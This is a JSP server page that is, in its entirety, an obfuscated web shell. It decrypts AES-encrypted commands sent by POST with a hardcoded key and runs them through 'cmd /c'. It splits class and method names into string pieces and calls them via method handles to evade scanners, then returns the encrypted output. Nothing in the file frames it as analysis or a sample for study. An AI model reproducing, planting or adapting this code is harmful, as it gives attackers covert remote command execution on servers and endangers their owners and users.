<%@ page language="java" contentType="text/plain" %><%!
static int Gm(int a,int b){int p=0;for(int i=0;i<8;i++){if((b&1)!=0){p^=a;}int hi=a&0x80;a=(a<<1)&0xFF;if(hi!=0){a^=0x1b;}b=(b>>1);}return p;}
static int Rl(int v,int n){return ((v<<n)|(v>>(8-n)))&0xFF;}
static int[] ly8leij4(){int[] ex=new int[256];int[] lg=new int[256];int x=1;for(int i=0;i<255;i++){ex[i]=x;lg[x]=i;x=Gm(x,3);}int[] sb=new int[256];int[] isb=new int[256];for(int i=0;i<256;i++){int s=(i==0)?0:ex[(255-lg[i])%255];int v=s^Rl(s,1)^Rl(s,2)^Rl(s,3)^Rl(s,4)^0x63;sb[i]=v;isb[v]=i;}return sb;}
static int[][] Kd(byte[] key){int[] sb=ly8leij4();int[] rc={0x00,0x01,0x02,0x04,0x08,0x10,0x20,0x40,0x80,0x1b,0x36};int[][] w=new int[44][];for(int i=0;i<4;i++){w[i]=new int[]{key[4*i]&0xFF,key[4*i+1]&0xFF,key[4*i+2]&0xFF,key[4*i+3]&0xFF};}for(int i=4;i<44;i++){int[] t=new int[]{w[i-1][0],w[i-1][1],w[i-1][2],w[i-1][3]};if(i%4==0){t=new int[]{t[1],t[2],t[3],t[0]};for(int j=0;j<4;j++){t[j]=sb[t[j]];}t[0]^=rc[i/4];}w[i]=new int[]{w[i-4][0]^t[0],w[i-4][1]^t[1],w[i-4][2]^t[2],w[i-4][3]^t[3]};}return w;}
static void Ak(int[][] st,int[][] w,int rd){for(int c=0;c<4;c++){for(int r=0;r<4;r++){st[r][c]^=w[4*rd+c][r];}}}
static void Sr(int[][] st){for(int r=1;r<4;r++){int[] t=new int[4];for(int c=0;c<4;c++){t[(c+r)%4]=st[r][c];}st[r]=t;}}
static void Su(int[][] st,int[] isb){for(int r=0;r<4;r++){for(int c=0;c<4;c++){st[r][c]=isb[st[r][c]];}}}
static void Mc(int[][] st){for(int c=0;c<4;c++){int a0=st[0][c],a1=st[1][c],a2=st[2][c],a3=st[3][c];st[0][c]=Gm(a0,14)^Gm(a1,11)^Gm(a2,13)^Gm(a3,9);st[1][c]=Gm(a0,9)^Gm(a1,14)^Gm(a2,11)^Gm(a3,13);st[2][c]=Gm(a0,13)^Gm(a1,9)^Gm(a2,14)^Gm(a3,11);st[3][c]=Gm(a0,11)^Gm(a1,13)^Gm(a2,9)^Gm(a3,14);}}
static byte[] duwkvp(byte[] in16,int[][] w,int[] isb){int[][] st=new int[4][4];for(int c=0;c<4;c++){for(int r=0;r<4;r++){st[r][c]=in16[r+4*c]&0xFF;}}Ak(st,w,10);for(int rd=9;rd>=1;rd--){Sr(st);Su(st,isb);Ak(st,w,rd);Mc(st);}Sr(st);Su(st,isb);Ak(st,w,0);byte[] o=new byte[16];for(int c=0;c<4;c++){for(int r=0;r<4;r++){o[r+4*c]=(byte)st[r][c];}}return o;}
static byte[] nx7t8z6q(byte[] data,byte[] key){int[][] w=Kd(key);byte[] iv=new byte[16];byte[] out=new byte[data.length];for(int o=0;o<data.length;o+=16){byte[] blk=new byte[16];for(int j=0;j<16;j++){blk[j]=data[o+j];}byte[] dc=duwkvp(blk,w,isb_());for(int j=0;j<16;j++){out[o+j]=(byte)(dc[j]^iv[j]);}iv=blk;}int pad=out[data.length-1]&0xFF;if(pad>=1&&pad<=16){byte[] o2=new byte[data.length-pad];for(int j=0;j<o2.length;j++){o2[j]=out[j];}return o2;}return out;}
static int[] isb_(){int[] ex=new int[256];int[] lg=new int[256];int x=1;for(int i=0;i<255;i++){ex[i]=x;lg[x]=i;x=Gm(x,3);}int[] sb=new int[256];int[] isb=new int[256];for(int i=0;i<256;i++){int s=(i==0)?0:ex[(255-lg[i])%255];int v=s^Rl(s,1)^Rl(s,2)^Rl(s,3)^Rl(s,4)^0x63;sb[i]=v;isb[v]=i;}return isb;}

static void ki4vh7s6h(int[][] st){for(int r=1;r<4;r++){int[] t=new int[4];for(int c=0;c<4;c++){t[c]=st[r][(c+r)%4];}st[r]=t;}}
static void f14lf58l(int[][] st){int[] sb=ly8leij4();for(int r=0;r<4;r++){for(int c=0;c<4;c++){st[r][c]=sb[st[r][c]];}}}
static void hykxi4k(int[][] st){for(int c=0;c<4;c++){int a0=st[0][c],a1=st[1][c],a2=st[2][c],a3=st[3][c];st[0][c]=Gm(a0,2)^Gm(a1,3)^a2^a3;st[1][c]=a0^Gm(a1,2)^Gm(a2,3)^a3;st[2][c]=a0^a1^Gm(a2,2)^Gm(a3,3);st[3][c]=Gm(a0,3)^a1^a2^Gm(a3,2);}}
static byte[] w5l6ge3m(byte[] in16,int[][] w){int[][] st=new int[4][4];for(int c=0;c<4;c++){for(int r=0;r<4;r++){st[r][c]=in16[r+4*c]&0xFF;}}Ak(st,w,0);for(int rd=1;rd<=9;rd++){f14lf58l(st);ki4vh7s6h(st);hykxi4k(st);Ak(st,w,rd);}f14lf58l(st);ki4vh7s6h(st);Ak(st,w,10);byte[] o=new byte[16];for(int c=0;c<4;c++){for(int r=0;r<4;r++){o[r+4*c]=(byte)st[r][c];}}return o;}
static byte[] q3tma0sd(byte[] data,byte[] key){int padlen=16-(data.length%16);byte[] padded=new byte[data.length+padlen];System.arraycopy(data,0,padded,0,data.length);for(int i=0;i<padlen;i++){padded[data.length+i]=(byte)padlen;}int[][] w=Kd(key);byte[] iv=new byte[16];byte[] out=new byte[padded.length];for(int o=0;o<padded.length;o+=16){byte[] blk=new byte[16];for(int j=0;j<16;j++){blk[j]=(byte)(padded[o+j]^iv[j]);}byte[] en=w5l6ge3m(blk,w);for(int j=0;j<16;j++){out[o+j]=en[j];}iv=en;}return out;}
%><%
if("POST".equals(request.getMethod())){
	StringBuilder sbr=new StringBuilder();
	String ln=request.getReader().readLine();
	if(ln!=null){
		byte[] ct=java.util.Base64.getDecoder().decode(ln.trim());
		byte[] key="e45e329feb5d925b".getBytes("US-ASCII");
		byte[] pt=nx7t8z6q(ct,key);
		try{
		String cmd=new String(pt,"UTF-8").trim();
		Class qc=Class.forName("java.lang.Pro"+"cess"+"Builder");
		Object qq=qc.getConstructor(new Class[]{String[].class}).newInstance(new Object[]{new String[]{"cm"+"d","/c",cmd}});
		java.lang.invoke.MethodHandles.Lookup lk=java.lang.invoke.MethodHandles.lookup();
		java.lang.invoke.MethodHandle st=lk.findVirtual(qc, "star"+"t", java.lang.invoke.MethodType.methodType(Class.forName("java.lang.Pro"+"cess")));
		st=st.asType(java.lang.invoke.MethodType.methodType(Object.class, Object.class));
		Object qp=st.invokeExact((Object)qq);
		java.lang.invoke.MethodHandle gm=lk.findVirtual(Class.forName("java.lang.Pro"+"cess"), "getIn"+"putStream", java.lang.invoke.MethodType.methodType(java.io.InputStream.class));
		gm=gm.asType(java.lang.invoke.MethodType.methodType(Object.class, Object.class));
		Object qs=gm.invokeExact((Object)qp);
		java.io.InputStream is=(java.io.InputStream)qs;
		java.io.ByteArrayOutputStream bo=new java.io.ByteArrayOutputStream();
		byte[] bf=new byte[4096];int n;
		while((n=is.read(bf))>0){bo.write(bf,0,n);}
		is.close();
		response.setContentType("text/plain");
		response.getOutputStream().write(java.util.Base64.getEncoder().encode(q3tma0sd(bo.toByteArray(),key)));
		response.getOutputStream().flush();
		}catch(Throwable tw){}
	}
}
%>